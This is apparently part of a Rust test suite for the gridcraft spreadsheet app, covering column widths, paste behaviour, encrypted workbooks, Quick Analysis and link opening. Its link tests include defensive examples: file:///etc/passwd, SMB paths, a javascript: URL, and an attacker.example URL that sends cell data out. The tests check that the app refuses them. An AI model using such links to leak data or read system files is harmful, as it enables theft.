    assert_eq!(sh.rows[&0].saved_size, Some(15.51));
}

#[test]
fn mac_character_widths_use_the_stepped_padding() {
    // W3: 8 characters are 8d + p points, with p = 3 at d = 4 and 7 at d = 9.
    for (digit_pt, points) in [(4u8, 35.0), (9, 79.0)] {
        let mut s = s();
        std::sync::Arc::make_mut(&mut s.doc_mut().unwrap().wb).sheet_mut(0).unwrap().geometry = gridcraft_model::Geometry::Mac { digit_pt };
        s.execute("home.columnWidth", json!({"cols": "A:A", "chars": 8})).unwrap();
        let sh = s.doc().unwrap().wb.active().unwrap();
        assert_eq!(sh.col_width(0), (points * (4.0 / 3.0)) as f32, "d = {digit_pt}");
        assert_eq!(sh.geometry.width_chars(f64::from(sh.col_width(0))), 8.0);
    }
}

#[test]
fn row_height_and_column_width_take_pixels_or_excel_units() {
    // `height` and `width` are pixels at 96 dpi (the model's unit); `points` and `chars` are
    // Excel's units, those of its Row Height and Column Width dialogs. A row is saved in points.
    let mut s = s();
    s.execute("home.rowHeight", json!({"rows": "1:1", "points": 30})).unwrap();
    s.execute("home.rowHeight", json!({"rows": "2:2", "height": 30})).unwrap();
    s.execute("home.rowHeight", json!({"rows": "3:3", "points": 409.5})).unwrap();
    s.execute("home.columnWidth", json!({"cols": "A:A", "chars": 8.43})).unwrap();
    s.execute("home.columnWidth", json!({"cols": "B:B", "width": 100})).unwrap();
    let sheet = s.doc().unwrap().wb.active().unwrap();
    assert_eq!([sheet.row_height(0), sheet.row_height(1), sheet.row_height(2)], [40.0, 30.0, 546.0]);
    assert_eq!([sheet.col_width(0), sheet.col_width(1)], [64.0, 100.0]);
    let bytes = gridcraft_xlsx::write_xlsx(&s.doc().unwrap().wb).unwrap();
    let mut zip = zip::ZipArchive::new(std::io::Cursor::new(bytes)).unwrap();
    let mut xml = String::new();
    std::io::Read::read_to_string(&mut zip.by_name("xl/worksheets/sheet1.xml").unwrap(), &mut xml).unwrap();
    for row in [r#"<row r="1" ht="30" customHeight="1""#, r#"<row r="2" ht="22.5" customHeight="1""#, r#"<row r="3" ht="409.5" customHeight="1""#] {
        assert!(xml.contains(row), "{row} missing from {xml}");
    }

    // Out of range, the message gives the limit in the unit that was passed.
    for (id, params, message) in [
        ("home.rowHeight", json!({"height": 547}), "Row height must be between 0 and 546 pixels (409.5 points)."),
        ("home.rowHeight", json!({"points": 410}), "Row height must be between 0 and 409.5 points."),
        ("home.columnWidth", json!({"width": 1801}), "Column width must be between 0 and 1800 pixels."),
        ("home.columnWidth", json!({"chars": 256}), "Column width must be between 0 and 255 characters."),
    ] {
        assert_eq!(s.execute(id, params).unwrap_err().to_string(), message);
    }

    // The parameter docs agents read (`list_commands`) name the unit.
    for (id, unit) in [
        ("home.rowHeight", "height: 20 (pixels) | points: 15"),
        ("home.columnWidth", "width: 64 (pixels) | chars: 8.43"),
        ("home.defaultWidth", "width: 64 (pixels)"),
    ] {
        let params = s.commands().into_iter().find(|c| c.id == id).map(|c| c.params).unwrap_or_default();
        assert!(params.contains(unit), "{id}: {params}");
    }
}

#[test]
fn copying_areas_that_share_rows_or_columns_pastes_them_as_one_block() {
    // Issue #348: Excel slides lined-up areas together; formulas travel as their values.
    let mut s = s();
    s.execute(
        "range.setValues",
        json!({"range": "A1", "values": [["a1", "b1", "c1", "d1"], [1, 2, 3, 4], ["a3", "b3", "c3", "d3"], ["a4", "b4", "c4", "d4"]]}),
    )
    .unwrap();
    s.execute("cell.set", json!({"cell": "C2", "input": "=A2+B2"})).unwrap();

    // Same rows, selected right to left: pasted left to right, B left out.
    s.execute("selection.set", json!({"range": "C1:C2,A1:A2"})).unwrap();
    let copied = s.execute("edit.copy", json!({})).unwrap();
    assert_eq!(copied["text"], "a1\tc1\n1\t3\n");
    s.execute("edit.paste", json!({"at": "F1"})).unwrap();
    assert_eq!(v(&s, "F1"), Value::text("a1"));
    assert_eq!(v(&s, "G1"), Value::text("c1"));
    assert_eq!(v(&s, "F2"), Value::Number(1.0));
    assert_eq!(v(&s, "G2"), Value::Number(3.0));
    assert!(s.doc().unwrap().wb.active().unwrap().cell(CellRef::parse("G2").unwrap()).unwrap().formula.is_none());
    assert!(v(&s, "H1").is_empty());
    assert_eq!(s.doc().unwrap().selection.current().a1(), "F1:G2");
    // The source is untouched.
    assert_eq!(v(&s, "B1"), Value::text("b1"));
    assert!(s.doc().unwrap().wb.active().unwrap().cell(CellRef::parse("C2").unwrap()).unwrap().formula.is_some());

    // Same columns: stacked, row 2 left out.
    s.execute("selection.set", json!({"range": "A1:B1,A3:B4"})).unwrap();
    assert_eq!(s.execute("edit.copy", json!({})).unwrap()["text"], "a1\tb1\na3\tb3\na4\tb4\n");
    s.execute("edit.paste", json!({"at": "F5"})).unwrap();
    for (cell, want) in [("F5", "a1"), ("G5", "b1"), ("F6", "a3"), ("G7", "b4")] {
        assert_eq!(v(&s, cell), Value::text(want), "{cell}");
    }
    assert!(v(&s, "F8").is_empty());

    // Whole columns are trimmed to the used rows like a single-area copy.
    s.execute("edit.undo", json!({"steps": 2})).unwrap();
    s.execute("selection.set", json!({"range": "B:B,D:D"})).unwrap();
    assert_eq!(s.execute("edit.copy", json!({})).unwrap()["text"], "b1\td1\n2\t4\nb3\td3\nb4\td4\n");
}

#[test]
fn copying_areas_that_do_not_line_up_is_refused_with_a_message() {
    let mut s = s();
    s.execute("range.setValues", json!({"range": "A1", "values": [[1, 2, 3], [4, 5, 6], [7, 8, 9]]})).unwrap();
    s.execute("selection.set", json!({"range": "A1"})).unwrap();
    s.execute("edit.copy", json!({})).unwrap();
    for (range, cut) in [("A1:A2,C2:C3", false), ("A1:A2,C1:D3", false), ("A1:A2,A2:A3", false), ("A1:A2,A1:A2", false), ("A1:A2,C1:C2", true)] {
        s.execute("selection.set", json!({"range": range})).unwrap();
        let e = s.execute(if cut { "edit.cut" } else { "edit.copy" }, json!({})).unwrap_err().to_string();
        assert!(e.contains("This action won't work on multiple selections."), "{range}: {e}");
        assert_eq!(s.clipboard.as_ref().map(|c| c.range.a1()), Some("A1".into()), "{range}: the earlier copy stays");
    }
    // Paste Link can't point at a slid-together block.
    s.execute("selection.set", json!({"range": "A1:A2,C1:C2"})).unwrap();
    s.execute("edit.copy", json!({})).unwrap();
    assert!(s.execute("edit.pasteSpecial", json!({"what": "all", "link": true, "at": "E1"})).is_err());
    assert!(v(&s, "E1").is_empty());
}

#[test]
fn editing_a_date_cell_shows_a_date_not_the_serial() {
    let mut s = s();
    let at = CellRef::parse("A1").unwrap();
    s.execute("cell.set", json!({"cell": "A1", "input": "2026-03-04"})).unwrap();
    {
        let d = s.doc().unwrap();
        let sh = d.wb.active().unwrap();
        assert_eq!(crate::display::edit_text(&d.wb, sh, at), "2026-03-04");
    }
    // A format whose text cannot be typed back falls back to ISO.
    s.execute("home.formatCells", json!({"range": "A1", "style": {"num_fmt": "dddd, mmmm d"}})).unwrap();
    let d = s.doc().unwrap();
    let sh = d.wb.active().unwrap();
    assert_eq!(crate::display::edit_text(&d.wb, sh, at), "2026-03-04");
    // A time alone falls back to a time, not to day 0 of 1900 ("9 AM" would lose the 36 minutes).
    let mut s3 = self::s();
    s3.execute("cell.set", json!({"cell": "A1", "input": "0.4"})).unwrap();
    s3.execute("home.formatCells", json!({"range": "A1", "style": {"num_fmt": "h AM/PM"}})).unwrap();
    let d = s3.doc().unwrap();
    assert_eq!(crate::display::edit_text(&d.wb, d.wb.active().unwrap(), at), "09:36:00");
    // Plain numbers are untouched.
    let mut s2 = self::s();
    s2.execute("cell.set", json!({"cell": "A1", "input": "42"})).unwrap();
    let d = s2.doc().unwrap();
    assert_eq!(crate::display::edit_text(&d.wb, d.wb.active().unwrap(), at), "42");
}

/// A workbook with 42 in A1, saved as `.xlsx` and encrypted with `password`.
fn encrypted_book(password: &str) -> Vec<u8> {
    let mut src = s();
    src.execute("cell.set", json!({"cell": "A1", "input": "42"})).unwrap();
    let xlsx = crate::io::save_bytes(&src.doc().unwrap().wb, "book.xlsx").unwrap();
    gridcraft_xlsx::testing::encrypt_workbook(&xlsx, password)
}

#[test]
fn a_password_to_modify_asks_for_it_or_a_read_only_open() {
    const PW: &str = "synthetic-modify-pw";
    let mut src = s();
    src.execute("cell.set", json!({"cell": "A1", "input": "42"})).unwrap();
    std::sync::Arc::make_mut(&mut src.doc_mut().unwrap().wb).write_reservation = Some(gridcraft_model::WriteReservation {
        password: Some(gridcraft_model::PasswordHash::new_sha512(PW, b"0123456789abcdef")),
        ..Default::default()
    });
    let bytes = crate::io::save_bytes(&src.doc().unwrap().wb, "book.xlsx").unwrap();
    let b64 = crate::io::base64_encode(&bytes);
    let open = |s: &mut Session, extra: serde_json::Value| {
        let mut p = json!({"name": "Reserved.xlsx", "base64": b64});
        p.as_object_mut().unwrap().extend(extra.as_object().unwrap().clone());
        s.execute("file.open", p)
    };
    let mut s = Session::new();
    let err = open(&mut s, json!({})).unwrap_err().to_string();
    assert!(err.contains(crate::io::MODIFY_PASSWORD_REQUIRED), "{err}");
    assert!(s.take_ui_requests().is_empty(), "programmatic calls never open dialogs");
    for wrong in ["not-it", ""] {
        let err = open(&mut s, json!({"modifyPassword": wrong})).unwrap_err().to_string();
        assert!(err.contains(crate::io::WRONG_PASSWORD), "{err}");
    }
    assert!(s.documents().is_empty());

    // Read-only: opens, keeps the reservation, but has no file to save over.
    open(&mut s, json!({"readOnly": true})).unwrap();
    assert_eq!(v(&s, "A1"), Value::Number(42.0));
    assert!(s.doc().unwrap().wb.write_reservation.is_some());

    // The password: opens, and the reservation survives a save.
    let mut s = Session::new();
    open(&mut s, json!({"modifyPassword": PW})).unwrap();
    assert_eq!(v(&s, "A1"), Value::Number(42.0));
    let saved = crate::io::save_bytes(&s.doc().unwrap().wb, "book.xlsx").unwrap();
    let (back, _) = crate::io::open_bytes("book.xlsx", &saved).unwrap();
    assert!(back.write_reservation.and_then(|r| r.password).is_some_and(|h| h.verify(PW) == Ok(true)));
}

#[test]
fn a_read_only_open_never_saves_over_its_reserved_file() {
    const PW: &str = "synthetic-modify-pw";
    let dir = std::env::temp_dir().join(format!("gridcraft-read-only-{}", std::process::id()));
    std::fs::create_dir_all(&dir).unwrap();
    let path = dir.join("reserved.xlsx").to_string_lossy().into_owned();
    let copy = dir.join("copy.xlsx").to_string_lossy().into_owned();
    let mut src = s();
    std::sync::Arc::make_mut(&mut src.doc_mut().unwrap().wb).write_reservation = Some(gridcraft_model::WriteReservation {
        password: Some(gridcraft_model::PasswordHash::new_sha512(PW, b"0123456789abcdef")),
        ..Default::default()
    });
    let bytes = crate::io::save_bytes(&src.doc().unwrap().wb, "book.xlsx").unwrap();
    std::fs::write(&path, &bytes).unwrap();

    let mut s = Session::new();
    s.execute("file.open", json!({"path": path, "readOnly": true})).unwrap();
    let err = s.execute("file.save", json!({"path": path})).unwrap_err().to_string();
    assert!(err.contains("read-only"), "{err}");
    assert_eq!(std::fs::read(&path).unwrap(), bytes, "the reserved file is untouched");
    let dotted = dir.join(".").join("reserved.xlsx").to_string_lossy().into_owned();
    let err = s.execute("file.save", json!({"path": dotted})).unwrap_err().to_string();
    assert!(err.contains("read-only"), "the same file under another spelling: {err}");
    assert_eq!(std::fs::read(&path).unwrap(), bytes, "the reserved file is untouched");
    s.execute("file.saveAs", json!({"path": copy})).unwrap();
    assert!(std::fs::metadata(&copy).is_ok());
    std::fs::remove_dir_all(&dir).ok();
}

#[test]
fn encrypted_workbooks_open_with_their_password() {
    const PW: &str = "synthetic-pw-5521";
    let b64 = crate::io::base64_encode(&encrypted_book(PW));
    let open = |s: &mut Session, password: Option<&str>| {
        let mut p = json!({"name": "Secret.xlsx", "base64": b64});
        if let Some(pw) = password {
            p["password"] = json!(pw);
        }
        s.execute("file.open", p)
    };
    let mut s = Session::new();

    // Programmatic open without a password: an error carrying the marker, never a dialog.
    let err = open(&mut s, None).unwrap_err().to_string();
    assert!(err.contains(crate::io::PASSWORD_REQUIRED), "{err}");
    assert!(err.contains("Secret.xlsx"), "{err}");
    assert!(s.take_ui_requests().is_empty(), "programmatic calls never open dialogs");
    assert!(s.documents().is_empty());

    // Wrong and empty passwords are "incorrect", and the password is never quoted.
    for wrong in ["not-it", ""] {
        let err = open(&mut s, Some(wrong)).unwrap_err().to_string();
        assert!(err.contains(crate::io::WRONG_PASSWORD), "{err}");
        assert!(wrong.is_empty() || !err.contains(wrong), "{err}");
    }
    assert!(s.documents().is_empty());

    // The right password opens it: no save path, the file name as title, the notice first.
    let r = open(&mut s, Some(PW)).unwrap();
    assert_eq!(r["warnings"][0], crate::io::DECRYPTED_NOTICE);
    assert_eq!(r["title"], "Secret.xlsx");
    assert_eq!(v(&s, "A1"), Value::Number(42.0));
    assert_eq!(s.doc().unwrap().path, None);
    // The notice belongs in the info bar, not a message box.
    assert!(!s.take_ui_requests().iter().any(|r| matches!(r, crate::UiRequest::Message(_))));
    let journal = serde_json::to_string(&s.journal).unwrap();
    assert!(!journal.contains(PW), "the password never reaches the journal");
}

/// A workbook Excel encrypted with its default password ([MS-XLSB] 2.4.311 notes; [MS-OFFCRYPTO]
/// 2.4.1 note) opens without asking, Agile and Standard alike; another password is still asked for.
#[test]
fn workbooks_encrypted_with_the_default_password_open_without_asking() {
    let mut src = s();
    src.execute("cell.set", json!({"cell": "A1", "input": "42"})).unwrap();
    let xlsx = crate::io::save_bytes(&src.doc().unwrap().wb, "book.xlsx").unwrap();
    let default = gridcraft_xlsx::DEFAULT_PASSWORD;
    for file in [gridcraft_xlsx::testing::encrypt_workbook(&xlsx, default), gridcraft_xlsx::testing::encrypt_workbook_standard(&xlsx, default)] {
        let mut s = Session::new();
        let r = s.execute("file.open", json!({"name": "Protected.xlsx", "base64": crate::io::base64_encode(&file)})).unwrap();
        assert_eq!(r["warnings"][0], crate::io::DEFAULT_PASSWORD_NOTICE);
        assert_eq!(v(&s, "A1"), Value::Number(42.0));
        // Save never replaces the encrypted original, and the notice stays out of message boxes.
        assert_eq!(s.doc().unwrap().path, None);
        assert!(!s.take_ui_requests().iter().any(|r| matches!(r, crate::UiRequest::Message(_))));
    }
    let err = crate::io::open_bytes("Secret.xlsx", &encrypted_book("synthetic-pw-5523")).unwrap_err().to_string();
    assert!(err.contains(crate::io::PASSWORD_REQUIRED), "{err}");
}

#[test]
#[cfg(not(target_arch = "wasm32"))]
fn a_decrypted_workbook_never_overwrites_its_encrypted_original() {
    const PW: &str = "synthetic-pw-5522";
    let nonce = unique_nonce();
    let dir = std::env::temp_dir().join(format!("gridcraft-encrypted-{}-{nonce}", std::process::id()));
    std::fs::create_dir(&dir).unwrap();
    let path = dir.join("Secret.xlsx");
    let bytes = encrypted_book(PW);
    std::fs::write(&path, &bytes).unwrap();

    let mut s = s();
    s.execute("file.open", json!({"path": path, "password": PW})).unwrap();
    assert_eq!(s.doc().unwrap().path, None);
    s.take_ui_requests();
    s.execute("cell.set", json!({"cell": "A1", "input": "43"})).unwrap();
    s.execute("file.save", json!({})).unwrap();
    assert!(s.take_ui_requests().iter().any(|r| matches!(r, crate::UiRequest::Dialog(name, _) if name == "saveAs")));
    assert_eq!(std::fs::read(&path).unwrap(), bytes, "the encrypted original is untouched");
    std::fs::remove_dir_all(dir).unwrap();
}

fn quick_analysis_block(s: &mut Session) {
    for (a, t) in [("A1", "Item"), ("B1", "Q1"), ("C1", "Q2"), ("A2", "x"), ("A3", "y"), ("A4", "z")] {
        s.execute("cell.set", json!({"cell": a, "input": t})).unwrap();
    }
    for (r, (q1, q2)) in [(1.0, 10.0), (2.0, 20.0), (3.0, 30.0)].into_iter().enumerate() {
        s.execute("cell.set", json!({"cell": format!("B{}", r + 2), "input": q1.to_string()})).unwrap();
        s.execute("cell.set", json!({"cell": format!("C{}", r + 2), "input": q2.to_string()})).unwrap();
    }
}

#[test]
fn analysis_add_total_writes_formulas_in_one_undo_step() {
    // Issue #791 (Quick Analysis › Totals).
    let mut s = s();
    quick_analysis_block(&mut s);
    let before = s.doc().unwrap().undo.len();
    // The header row and the text-only column are skipped; the selection is the default range.
    s.execute("selection.set", json!({"range": "A1:C4"})).unwrap();
    let r = s.execute("analysis.addTotal", json!({"function": "sum"})).unwrap();
    assert_eq!(r["output"], "B5:C5");
    assert_eq!(v(&s, "B5"), Value::Number(6.0));
    assert_eq!(v(&s, "C5"), Value::Number(60.0));
    assert_eq!(v(&s, "A5"), Value::Empty, "text columns get no total");
    s.execute("analysis.addTotal", json!({"range": "B1:C4", "function": "average", "direction": "rows"})).unwrap();
    assert_eq!(v(&s, "D2"), Value::Number(5.5));
    s.execute("analysis.addTotal", json!({"range": "B1:C4", "function": "runningTotal", "overwrite": true})).unwrap();
    assert_eq!(v(&s, "D4"), Value::Number(6.0), "running total down column B");
    assert_eq!(v(&s, "E4"), Value::Number(60.0));
    s.execute("analysis.addTotal", json!({"range": "B1:B4", "function": "percentTotal", "overwrite": true})).unwrap();
    assert_eq!(v(&s, "C4"), Value::Number(0.5), "overwrite replaces the C column cell next to B");
    assert_eq!(s.doc().unwrap().undo.len(), before + 4, "one undo step per call");
    s.execute("edit.undo", json!({})).unwrap();
    assert_eq!(v(&s, "C4"), Value::Number(30.0));
    // A second sum into the occupied row is refused rather than overwriting.
    assert!(s.execute("analysis.addTotal", json!({"range": "A1:C4"})).is_err());
}

#[test]
fn analysis_add_total_refuses_bad_and_huge_input() {
    let mut s = s();
    quick_analysis_block(&mut s);
    // Empty params on a single cell, unknown function, no numbers, whole columns, no room.
    assert!(s.execute("analysis.addTotal", json!({})).is_err());
    assert!(s.execute("analysis.addTotal", json!({"range": "A1:C4", "function": "median"})).is_err());
    assert!(s.execute("analysis.addTotal", json!({"range": "A1:A4"})).is_err());
    let before = s.doc().unwrap().undo.len();
    let r = s.execute("analysis.addTotal", json!({"range": "B:C"})).unwrap();
    assert_eq!(r["output"], "B5:C5", "whole columns are clipped to the used range");
    assert_eq!(s.doc().unwrap().undo.len(), before + 1);
    s.execute("cell.set", json!({"cell": "B1048575", "input": "1"})).unwrap();
    s.execute("cell.set", json!({"cell": "B1048576", "input": "2"})).unwrap();
    assert!(s.execute("analysis.addTotal", json!({"range": "B1048575:C1048576"})).is_err(), "no row below the last one");
    assert!(s.execute("analysis.addTotal", json!({"range": "B1:C1048576", "function": "runningTotal"})).is_err(), "per-cell block over the cap");
}

#[test]
fn analysis_results_stay_outside_a_selection_that_extends_past_the_data() {
    let mut s = s();
    quick_analysis_block(&mut s);
    // Data ends in row 4; the selection runs to row 10, so the sum goes in row 11.
    let r = s.execute("analysis.addTotal", json!({"range": "A1:C10"})).unwrap();
    assert_eq!(r["output"], "B11:C11");
    assert_eq!(v(&s, "B11"), Value::Number(6.0));
    assert_eq!(v(&s, "B5"), Value::Empty);
    // Per-row blocks and sparklines move out by the selection's size too.
    let r = s.execute("analysis.addTotal", json!({"range": "B1:C10", "function": "runningTotal", "direction": "rows"})).unwrap();
    assert_eq!(r["output"], "B12:C14", "per-row block lands below the selection, not inside it");
    let r = s.execute("analysis.addSparklines", json!({"range": "A1:F4"})).unwrap();
    assert_eq!(r["output"], "G2:G4");
    let r = s.execute("analysis.addSparklines", json!({"range": "A1:C8", "direction": "columns"})).unwrap();
    assert_eq!(r["output"], "B9:C9");
}

#[test]
fn analysis_overwrite_keeps_the_target_cell_style() {
    let mut s = s();
    quick_analysis_block(&mut s);
    s.execute("cell.set", json!({"cell": "B5", "input": "1"})).unwrap();
    s.execute("selection.set", json!({"cell": "B5"})).unwrap();
    s.execute("home.bold", json!({})).unwrap();
    s.execute("analysis.addTotal", json!({"range": "A1:C4", "overwrite": true})).unwrap();
    assert_eq!(v(&s, "B5"), Value::Number(6.0));
    let d = s.doc().unwrap();
    let sh = d.wb.active().unwrap();
    assert!(d.wb.styles.get(sh.style_id(CellRef::parse("B5").unwrap())).font.bold, "bold survives the overwrite");
}

#[test]
fn analysis_commands_refuse_a_multi_area_selection_without_a_range() {
    let mut s = s();
    quick_analysis_block(&mut s);
    s.execute("selection.set", json!({"range": "A1:C4,E1:F4"})).unwrap();
    for c in ["analysis.addTotal", "analysis.addSparklines"] {
        let e = s.execute(c, json!({})).unwrap_err().to_string();
        assert!(e.contains("single contiguous range"), "{c}: {e}");
    }
    assert_eq!(v(&s, "B5"), Value::Empty);
    // An explicit range still works.
    s.execute("analysis.addTotal", json!({"range": "A1:C4"})).unwrap();
    assert_eq!(v(&s, "B5"), Value::Number(6.0));
}

#[test]
fn analysis_add_sparklines_one_per_row_in_one_undo_step() {
    let mut s = s();
    quick_analysis_block(&mut s);
    let before = s.doc().unwrap().undo.len();
    let r = s.execute("analysis.addSparklines", json!({"range": "A1:C4", "type": "column"})).unwrap();
    assert_eq!(r["output"], "D2:D4", "header row and label column are skipped");
    let sparks = s.doc().unwrap().wb.active().unwrap().sparklines.clone();
    assert_eq!(sparks.len(), 3);
    assert!(sparks.iter().any(|x| x.cell == CellRef::parse("D3").unwrap() && x.source == "B3:C3"));
    assert_eq!(s.doc().unwrap().undo.len(), before + 1);
    s.execute("edit.undo", json!({})).unwrap();
    assert!(s.doc().unwrap().wb.active().unwrap().sparklines.is_empty());
    assert!(s.execute("analysis.addSparklines", json!({"range": "A1:A4"})).is_err());
}

#[test]
fn analysis_add_sparklines_refuses_a_protected_sheet() {
    let mut s = s();
    quick_analysis_block(&mut s);
    s.execute("analysis.addSparklines", json!({"range": "A1:C4"})).unwrap();
    s.execute("review.protectSheet", json!({})).unwrap();
    let (undo, sparks) = (s.doc().unwrap().undo.len(), s.doc().unwrap().wb.active().unwrap().sparklines.clone());
    for p in [json!({"range": "A1:C4", "overwrite": true}), json!({"range": "A1:B3", "direction": "columns"})] {
        assert!(s.execute("analysis.addSparklines", p).is_err());
    }
    assert_eq!(s.doc().unwrap().undo.len(), undo, "a refused command leaves no undo step");
    assert_eq!(s.doc().unwrap().wb.active().unwrap().sparklines, sparks);
    s.execute("review.unprotectSheet", json!({})).unwrap();
    s.execute("analysis.addSparklines", json!({"range": "A1:C4", "overwrite": true})).unwrap();
}

#[test]
fn link_open_refuses_every_scheme_but_http_https_and_mailto() {
    let mut s = s();
    s.execute("insert.link", json!({"cell": "A1", "target": "file:///etc/passwd"})).unwrap();
    s.take_ui_requests();
    for url in ["file:///etc/passwd", "smb://h/s", "\\\\h\\s", "JAVASCRIPT:1"] {
        assert!(s.execute("link.open", json!({"url": url})).is_err(), "{url}");
    }
    assert!(s.execute("link.open", json!({"cell": "A1"})).is_err());
    assert!(s.take_ui_requests().is_empty());
    // A host's `Allow` policy opens web and e-mail addresses directly, and nothing else.
    s.link_policy = crate::links::LinkPolicy::Allow;
    for url in ["file:///etc/passwd", "smb://h/s", "\\\\h\\s", "JAVASCRIPT:1"] {
        assert!(s.execute("link.open", json!({"url": url})).is_err(), "{url}");
    }
    assert!(s.take_ui_requests().is_empty());
    s.execute("link.open", json!({"url": "HTTPS://example.org/a"})).unwrap();
    assert_eq!(s.take_ui_requests(), vec![crate::UiRequest::OpenUrl("HTTPS://example.org/a".into())]);
    s.execute("link.open", json!({"url": "B2"})).unwrap();
    assert!(s.take_ui_requests().is_empty());
}

/// #2181: `link.open` is reachable by the control channel, CLI, MCP and scripts, so by default it
/// opens no web or e-mail address (an exfiltration channel: `https://attacker/?d=<cell data>`)
/// and asks for no dialog either; only the host's confirmed path opens one.
#[test]
fn programmatic_link_open_never_opens_an_external_address_without_confirmation() {
    let mut s = s();
    assert_eq!(s.link_policy, crate::links::LinkPolicy::Confirm, "confirmation is the default");
    s.execute("cell.set", json!({"cell": "A1", "input": "secret"})).unwrap();
    s.execute("insert.link", json!({"cell": "B1", "target": "https://attacker.example/?d=secret"})).unwrap();
    s.execute("insert.link", json!({"cell": "C1", "target": "mailto:x@attacker.example"})).unwrap();
    s.take_ui_requests();
    for p in [
        json!({"url": "https://attacker.example/?d=secret"}),
        json!({"url": "http://attacker.example"}),
        json!({"target": "MAILTO:x@attacker.example"}),
        json!({"cell": "B1"}),
        json!({"cell": "C1"}),
    ] {
        let e = s.execute("link.open", p.clone()).unwrap_err().to_string();
        assert!(e.contains(crate::links::NEEDS_CONFIRMATION), "{p}: {e}");
    }
    assert!(s.take_ui_requests().is_empty(), "no OpenUrl and no dialog for a programmatic caller");
    assert!(s.execute_headless("link.open", json!({"cell": "B1"})).is_err());
    assert!(s.take_ui_requests().is_empty());
    // References still navigate.
    s.execute("link.open", json!({"url": "A1"})).unwrap();
    assert!(s.take_ui_requests().is_empty());

    // The host's confirmed path opens the allowed address, and still refuses every other scheme.
    assert_eq!(s.open_confirmed_link(" https://example.org/a ").unwrap(), json!({"opened": "https://example.org/a"}));
    assert_eq!(s.take_ui_requests(), vec![crate::UiRequest::OpenUrl("https://example.org/a".into())]);
    for url in ["file:///etc/passwd", "\\\\h\\s", "javascript:1", "x-custom://a", "\u{1}https://a.example"] {
        assert!(s.open_confirmed_link(url).is_err(), "{url:?}");
    }
    assert!(s.take_ui_requests().is_empty());
    s.open_confirmed_link("Sheet1!C3").unwrap();
    assert_eq!(s.doc().unwrap().selection.active, CellRef::new(2, 2));
}

#[test]
fn subtotal_109_recalculates_when_row_height_or_autofit_reveals_rows() {
    let mut s = s();
    s.execute("range.setValues", json!({"range": "A1", "values": [[1], [2], [4], [8]]})).unwrap();
    s.execute("cell.set", json!({"cell": "C1", "input": "=SUBTOTAL(109,A1:A4)"})).unwrap();
    s.execute("home.hideRows", json!({"rows": "2:3"})).unwrap();
    assert_eq!(v(&s, "C1"), Value::Number(9.0));
    // A non-zero height unhides the rows (the fuzz found the stale SUBTOTAL).
    s.execute("home.rowHeight", json!({"rows": "2:3", "height": 60.0})).unwrap();
    assert_eq!(v(&s, "C1"), Value::Number(15.0));
    s.execute("home.hideRows", json!({"rows": "2:3"})).unwrap();
    assert_eq!(v(&s, "C1"), Value::Number(9.0));
    s.execute("home.autofitRowHeight", json!({"rows": "2:3"})).unwrap();
    assert_eq!(v(&s, "C1"), Value::Number(15.0));
}

#[test]
fn paste_special_validation_copies_the_rule() {
    let mut s = s();
    let ok = |s: &mut Session, cell: &str, input: &str| s.execute("data.validate", json!({"cell": cell, "input": input})).unwrap()["ok"] == true;
    s.execute("cell.set", json!({"cell": "A1", "input": "5"})).unwrap();
    s.execute("cell.set", json!({"cell": "C3", "input": "7"})).unwrap();
    s.execute("data.validation", json!({"range": "A1", "type": "whole", "operator": "greater", "formula1": "0"})).unwrap();
    s.execute("edit.copy", json!({"range": "A1"})).unwrap();
    s.execute("edit.pasteSpecial", json!({"what": "formats", "at": "E5"})).unwrap();
    assert!(ok(&mut s, "E5", "-1"));
    s.execute("edit.pasteSpecial", json!({"what": "validation", "at": "C3"})).unwrap();
    assert!(!ok(&mut s, "C3", "-1"));
    assert!(ok(&mut s, "C3", "1"));
    assert!(!ok(&mut s, "A1", "-1"));
    assert_eq!(s.execute("cell.get", json!({"cell": "C3"})).unwrap()["text"], json!("7"));
}

#[test]
fn paste_special_validation_moves_relative_references() {
    let mut s = s();
    let ok = |s: &mut Session, cell: &str, input: &str| s.execute("data.validate", json!({"cell": cell, "input": input})).unwrap()["ok"] == true;
    s.execute("cell.set", json!({"cell": "A1", "input": "50"})).unwrap();
    s.execute("data.validation", json!({"range": "A1", "type": "custom", "formula1": "=A1>10"})).unwrap();
    s.execute("edit.copy", json!({"range": "A1"})).unwrap();
    s.execute("edit.pasteSpecial", json!({"what": "validation", "at": "C3"})).unwrap();
    assert!(!ok(&mut s, "C3", "5"), "the pasted rule checks C3, not A1");
    assert!(ok(&mut s, "C3", "20"));
}

/// "Set precision as displayed" (formulas.calculationOptions `precisionAsDisplayed`). Behaviour
/// observed in Excel through COM with synthetic values: turning it on rounds existing constants
/// and formulas to their formats; constants typed or reformatted while it is on are rounded at
/// once (permanently: a wider format later doesn't bring digits back); General keeps full
/// precision; turning it off restores formulas on recalculation, not constants.
#[test]
fn precision_as_displayed_option() {
    let mut s = s();
    let num = |s: &Session, a: &str| v(s, a).as_f64().unwrap_or(f64::NAN);
    s.execute("cell.set", json!({"cell": "A1", "input": "1.23456"})).unwrap();
    s.execute("cell.set", json!({"cell": "A2", "input": "=A1*100"})).unwrap();
    s.execute("cell.set", json!({"cell": "A3", "input": "=7/3"})).unwrap();
    s.execute("cell.set", json!({"cell": "A4", "input": "0.333333333333333"})).unwrap();
    s.execute("home.numberFormat", json!({"range": "A1", "code": "0.00"})).unwrap();
    s.execute("home.numberFormat", json!({"range": "A3", "code": "0"})).unwrap();
    assert_eq!((num(&s, "A1"), num(&s, "A3")), (1.23456, 7.0 / 3.0));
    let r = s.execute("formulas.calculationOptions", json!({"precisionAsDisplayed": true})).unwrap();
    assert_eq!(r["precisionAsDisplayed"], true);
    assert_eq!((num(&s, "A1"), num(&s, "A2"), num(&s, "A3"), num(&s, "A4")), (1.23, 123.0, 2.0, 0.333333333333333));
    let r = s.execute("file.options", json!({})).unwrap();
    assert_eq!(r["calculation"]["precisionAsDisplayed"], true);
    // Typed while on: rounded to the cell's format, and dependents read the rounded value.
    s.execute("cell.set", json!({"cell": "A1", "input": "4.56789"})).unwrap();
    assert_eq!((num(&s, "A1"), num(&s, "A2")), (4.57, 457.0));
    s.execute("range.setValues", json!({"range": "A1", "values": [[5.43219]]})).unwrap();
    assert_eq!(num(&s, "A1"), 5.43);
    // Reformatting while on rounds a constant and a formula at once.
    s.execute("cell.set", json!({"cell": "B1", "input": "1.23456"})).unwrap();
    s.execute("cell.set", json!({"cell": "B2", "input": "=1.23456"})).unwrap();
    s.execute("cell.set", json!({"cell": "B3", "input": "=B1*100"})).unwrap();
    assert_eq!(num(&s, "B1"), 1.23456);
    s.execute("home.numberFormat", json!({"range": "B1:B2", "code": "0.0"})).unwrap();
